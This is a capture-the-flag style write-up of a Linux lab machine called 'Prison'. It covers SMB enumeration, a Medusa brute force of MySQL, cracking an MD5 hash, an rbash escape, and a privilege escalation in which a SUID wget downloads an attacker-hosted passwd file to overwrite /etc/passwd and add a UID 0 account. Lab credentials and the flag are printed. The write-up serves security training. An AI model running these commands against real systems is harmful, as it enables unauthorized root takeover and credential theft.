# PRISON – Cybersecurity Lab

## 📌 Overview

Prison is a hands-on Linux penetration testing lab focused on network enumeration, SMB service analysis, MySQL authentication testing, password hash cracking, SSH authentication, restricted shell analysis, and Linux privilege escalation through a misconfigured SUID Wget binary.

The objective was to identify exposed services, enumerate valid usernames through SMB, discover MySQL credentials using Medusa, extract and crack a user's MD5 password hash, obtain SSH access as the harry user, bypass the restricted Bash environment, identify a vulnerable SUID binary, exploit Wget's file overwrite capability to modify `/etc/passwd`, create a root-privileged user, and obtain root access.

## 🎯 Objectives

- Identify open ports and running services.
- Perform network enumeration using Nmap.
- Enumerate SMB users and shares using Enum4linux.
- Identify valid local usernames.
- Discover MySQL credentials using Medusa.
- Authenticate to the MySQL database.
- Enumerate database tables and user records.
- Extract the harry user's password hash.
- Crack the MD5 hash using CrackStation.
- Establish SSH access using recovered credentials.
- Identify the restricted Bash shell (rbash).
- Change the restricted shell to a normal Bash shell.
- Enumerate SUID binaries.
- Identify SUID-enabled Wget.
- Analyze the security impact of the SUID misconfiguration.
- Modify `/etc/passwd` using Wget.
- Create a user with UID/GID 0 privileges.
- Obtain root access.
- Retrieve the final flag.

## 🖥️ Lab Information

| Detail | Information |
|---|---|
| Machine Name | Prison |
| Hostname | Prison |
| Target IP | 10.0.0.168 |
| Operating System | Linux (Ubuntu 16.04.7 LTS) |
| Domain | N/A |
| Initial Credentials | harry:ilovesecurity |
| ICMP Response | Yes |
| Firewall | Yes |
| SSH Port | 22 |
| HTTP Port | 80 |
| SMB Ports | 139, 445 |
| MySQL Port | 3306 |
| SMB Service | Samba |
| Database Service | MySQL |
| MySQL Credentials | root:toor |
| Initial Access | SSH |
| Initial User | harry |
| Initial Shell | Restricted Bash (rbash) |
| Privilege Escalation | SUID Wget |
| Vulnerable Binary | /usr/bin/wget |
| Modified File | /etc/passwd |
| Privileged User Created | kiran |
| Final Access | Root |
| Final Flag | e0b0e426497fb96946dfb636c2ece39a |

## 🛠️ Tools Used

- Nmap – Network and port scanning
- Enum4linux – SMB user and share enumeration
- Medusa – MySQL password auditing
- MySQL Client – Database authentication and enumeration
- CrackStation – MD5 password hash cracking
- SSH – Remote system access
- Linux Commands – User and system enumeration
- chsh – Login shell modification
- find – SUID binary discovery
- Wget – File downloading and transfer
- Python HTTP Server – Hosting the modified passwd file
- Linux Permissions – SUID analysis
- `/etc/passwd` – Linux account management
- Bash – Shell access and privilege verification

## 🔍 Methodology

### 1. Network Enumeration – Nmap

Started with an Nmap scan against the target to identify open ports and running services.

```bash
nmap 10.0.0.168
```

The scan identified five open TCP ports:

| Port | Service |
|---|---|
| 22 | SSH |
| 80 | HTTP |
| 139 | NetBIOS-SSN |
| 445 | SMB |
| 3306 | MySQL |

Important findings:

- SSH was accessible on port 22.
- HTTP was accessible on port 80.
- Samba services were running on ports 139 and 445.
- MySQL was exposed on port 3306.

The SMB and MySQL services were selected for further enumeration.

### 2. SMB Enumeration – Enum4linux

Used Enum4linux to enumerate SMB users, shares, and workgroup information.

```bash
enum4linux -a 10.0.0.168
```

Finding:

- Workgroup identified as WORKGROUP.
- Hostname identified as PRISON.
- A valid local account named `harry` was discovered.
- SMB shares included `print$`, `keys`, and `IPC$`.

The discovered username `harry` was used during further credential investigation.

### 3. MySQL Password Auditing – Medusa

The exposed MySQL service was investigated for weak default credentials.

Used Medusa to test the root account against the MySQL service.

```bash
medusa -h 10.0.0.168 -u root -p mysql -M mysql
```

Finding:

Successfully identified the MySQL credentials:

```text
Username: root
Password: toor
```

The discovered credentials provided access to the MySQL database.

### 4. MySQL Database Enumeration

Connected to the MySQL service using the recovered credentials.

```bash
mysql -h 10.0.0.168 -u root -p
```

Provided the password:

```text
toor
```

After successful authentication, investigated the available database records.

Executed the following SQL query:

```sql
select * from user;
```

Finding:

The user table contained an account named `Harry` and its associated password hash.

The extracted MD5 hash was:

```text
50350a7d6eefcc38e3deb2da5c7bddb
```

The hash was saved for password recovery.

### 5. Password Hash Cracking – CrackStation

Submitted the extracted MD5 hash to the CrackStation online password-cracking service.

Finding:

- Hash Type: MD5
- Username: harry
- Recovered Password: ilovesecurity

Successfully recovered the valid credentials:

```text
Username: harry
Password: ilovesecurity
```

These credentials were used to establish SSH access.

### 6. SSH Authentication

Connected to the target machine using the recovered credentials.

```bash
ssh harry@10.0.0.168
```

Entered the recovered password when prompted:

```text
ilovesecurity
```

Finding:

- SSH authentication was successful.
- The target hostname was confirmed as Prison.
- Obtained shell access as the `harry` user.
- The login environment was identified as Ubuntu 16.04.7 LTS.

### 7. Restricted Shell Analysis – rbash

After obtaining SSH access, inspected the system's user configuration.

```bash
cat /etc/passwd
```

Finding:

The harry account was configured with:

```text
rbash
```

Restricted Bash limits the commands and operations available to the user.

This restricted environment limited further Linux enumeration.

### 8. Restricted Shell Bypass

Changed the login shell from restricted Bash to normal Bash.

Executed:

```bash
chsh -s /bin/bash
```

Provided the required password when prompted.

After changing the shell, disconnected and reconnected through SSH.

Verified the updated shell configuration:

```bash
cat /etc/passwd
```

Finding:

- The harry account's shell was changed from rbash to `/bin/bash`.
- Successfully obtained a fully functional Bash environment.
- Continued Linux privilege enumeration.

### 9. SUID Binary Enumeration

Enumerated SUID-enabled files across the target system.

Executed:

```bash
find / -perm -u=s
```

Finding:

The enumeration identified several SUID binaries.

One particularly important finding was:

```text
/usr/bin/wget
```

The Wget binary had the SUID permission enabled.

This was a critical security misconfiguration because Wget could perform file download and overwrite operations with elevated effective privileges.

### 10. SUID Wget Vulnerability Analysis

Investigated the security impact of the SUID-enabled Wget binary.

Wget supports downloading remote files and writing their contents to a specified destination.

When executed with elevated privileges, this functionality can potentially allow unauthorized modification of sensitive system files.

The target's `/etc/passwd` file was identified as a potential target because it stores local account information.

### 11. Modified passwd File Preparation

Prepared a modified copy of `/etc/passwd` locally.

The modified file included a new user account:

```text
Username: kiran
UID: 0
GID: 0
```

A known password hash was configured for the new account.

Setting both UID and GID to 0 provided the new account with root-level privileges.

Hosted the modified passwd file using a local HTTP server on the attacking machine.

The attacker's HTTP server address was:

```text
192.168.0.101
```

### 12. Privilege Escalation – SUID Wget

Used the SUID-enabled Wget binary on the target to download the modified passwd file and overwrite the original system password file.

Executed:

```bash
wget http://192.168.0.101/passwd -O /etc/passwd
```

Explanation:

- `wget` downloads the remote file.
- `http://192.168.0.101/passwd` specifies the attacker's hosted file.
- `-O` specifies the output destination.
- `/etc/passwd` is the destination system file.

Because Wget had SUID permissions, the file overwrite operation was performed with elevated privileges.

Finding:

- The modified passwd file was successfully downloaded.
- The original `/etc/passwd` file was replaced.
- The new `kiran` account was added with UID/GID 0.

### 13. Root Access Through the New User

After modifying `/etc/passwd`, verified the presence of the newly created account.

The new account was:

```text
kiran
```

Switched to the newly created user using its configured password.

Because the account had UID/GID 0, it provided root-level privileges.

Successfully obtained root shell access.

### 14. Root Access Verification

Verified the current user identity:

```bash
whoami
```

The output confirmed root-level access.

The new user had the following account properties:

```text
UID: 0
GID: 0
```

This confirmed successful privilege escalation.

## POST-EXPLOITATION

### 15. Final Flag Discovery

Navigated to the root user's home directory:

```bash
cd ~
```

Listed the available files:

```bash
ls
```

Discovered the final flag file:

```text
flag.txt
```

Retrieved the flag:

```bash
cat flag.txt
```

**Final Flag:**

```text
e0b0e426497fb96946dfb636c2ece39a
```

The final flag was successfully retrieved.

## 📸 Screenshots

Recommended evidence to include in the GitHub repository:

1. Nmap port scan.
2. Open ports and service identification.
3. Enum4linux SMB enumeration.
4. Discovered harry username.
5. SMB share enumeration.
6. Medusa MySQL password auditing.
7. Successful MySQL credentials.
8. MySQL database authentication.
9. User table enumeration.
10. Extracted MD5 password hash.
11. CrackStation password recovery.
12. Recovered harry credentials.
13. SSH authentication.
14. Initial harry shell access.
15. `/etc/passwd` restricted shell identification.
16. chsh shell modification.
17. Successful Bash shell access.
18. SUID binary enumeration.
19. SUID Wget identification.
20. Modified passwd file preparation.
21. Local HTTP server.
22. Wget file overwrite operation.
23. New kiran account verification.
24. Root access verification.
25. Final flag discovery.

## 📚 Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- SMB Enumeration
- Enum4linux
- Username Discovery
- MySQL Service Enumeration
- Medusa
- Database Authentication
- SQL Query Execution
- Password Hash Extraction
- MD5 Hash Identification
- CrackStation
- SSH Authentication
- Linux User Enumeration
- Restricted Bash Analysis
- Shell Configuration
- chsh
- SUID Binary Enumeration
- Linux File Permission Analysis
- Wget Analysis
- Arbitrary File Overwrite
- `/etc/passwd` Analysis
- UID/GID 0 Account Creation
- Linux Privilege Escalation
- Root Access Verification
- Post-Exploitation
- Security Documentation

## ⚠️ Security Findings

| Finding | Security Impact |
|---|---|
| Exposed SMB services | Increases the system's attack surface. |
| SMB information disclosure | May reveal valid usernames and share information. |
| Exposed MySQL service | Allows external authentication attempts. |
| Weak MySQL root credentials | May provide unauthorized database access. |
| Weak user password hash | Allows password recovery through offline or online cracking. |
| Restricted shell configuration | Limits user commands but does not replace proper privilege controls. |
| SUID-enabled Wget | May allow unauthorized modification of privileged system files. |
| Writable system account configuration through SUID Wget | Can enable creation of unauthorized root-level accounts. |
| Improper SUID permissions | May result in complete system compromise. |

## ⚠️ Disclaimer

This project was performed in a controlled cybersecurity training environment for educational purposes.

All security testing should be conducted only on systems you own or have explicit authorization to assess.

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security
